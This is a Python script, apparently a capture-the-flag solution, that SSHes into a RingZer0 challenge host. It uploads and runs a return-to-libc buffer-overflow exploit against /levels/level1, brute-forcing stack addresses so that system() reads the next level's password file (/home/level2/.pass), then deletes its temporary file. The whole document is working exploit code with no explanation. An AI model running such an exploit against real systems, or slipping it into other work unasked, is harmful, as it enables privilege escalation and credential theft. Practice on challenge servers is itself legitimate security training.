#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
NONCE = os.environ.get("VERIFY_NONCE", "manual")

REMOTE = r'''#!/usr/bin/python2
import os, re, struct, subprocess, sys, time
OFFSET = 1036
SYSTEM = 0xb7e24040
EXIT = 0xb7e16990
CMDS = [
    'cat /home/level2/.pass #',
    'id; cat /home/level2/.pass #',
]

def p32(x):
    return struct.pack('<I', x)

def make(cmd, arg):
    s = cmd + 'A' * (OFFSET - len(cmd)) + p32(SYSTEM) + p32(EXIT) + p32(arg)
    if '\x00' in s or '\x0a' in s:
        return None
    return s

def run(payload):
    p = subprocess.Popen(['/levels/level1', payload], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    t = time.time()
    while p.poll() is None and time.time() - t < 0.35:
        time.sleep(0.01)
    if p.poll() is None:
        try:
            p.kill()
        except Exception:
            pass
    return p.communicate()

addrs = []
for center in [0xbffff490, 0xbffff090, 0xbfffec90, 0xbfffe890, 0xbfffe490, 0xbfffe090,
               0xbfffd890, 0xbfffd090, 0xbfffc890, 0xbfffc090, 0xbfffb890, 0xbfffb090,
               0xbfffa890, 0xbfffa090, 0xbfff9890, 0xbfff9090, 0xbfff8890, 0xbfff8090,
               0xbfff7890, 0xbfff7090, 0xbfff6890, 0xbfff6090]:
    for d in range(-0x1800, 0x1801, 4):
        a = (center + d) & 0xffffffff
        if a not in addrs:
            addrs.append(a)

seen = 0
for cmd in CMDS:
    for a in addrs:
        payload = make(cmd, a)
        if payload is None:
            continue
        out, err = run(payload)
        text = out + '\n' + err
        m = re.search(r'FLAG-[A-Za-z0-9_{}()@!#$%^&*+=:;,.?/|~`\'"<>\\\[\]-]+', text)
        if m:
            print('FOUND_ARG=%#x' % a)
            print('FLAG=%s' % m.group(0))
            sys.exit(0)
        seen += 1
        if seen % 2000 == 0:
            print('PROGRESS %d last=%#x cmd=%r' % (seen, a, cmd))
            sys.stdout.flush()
print('NO_FLAG tried=%d' % seen)
sys.exit(1)
'''


def quote(s):
    return "'" + s.replace("'", "'\\''") + "'"


def main():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username="level1", password="level1", timeout=12)
    path = "/tmp/codex_l1_%d.py" % int(time.time())
    cmd = "cat > %s <<'PY'\n%s\nPY\nchmod 700 %s\n/usr/bin/python2 %s; rc=$?; rm -f %s; exit $rc" % (
        path,
        REMOTE,
        path,
        path,
        path,
    )
    stdin, stdout, stderr = c.exec_command(cmd, timeout=240)
    out = stdout.read().decode("latin-1", "replace")
    err = stderr.read().decode("latin-1", "replace")
    rc = stdout.channel.recv_exit_status()
    print("NONCE:%s" % NONCE)
    print(out, end="" if out.endswith("\n") else "\n")
    if err:
        print("STDERR:")
        print(err, end="" if err.endswith("\n") else "\n")
    print("RC:%d" % rc)
    c.close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
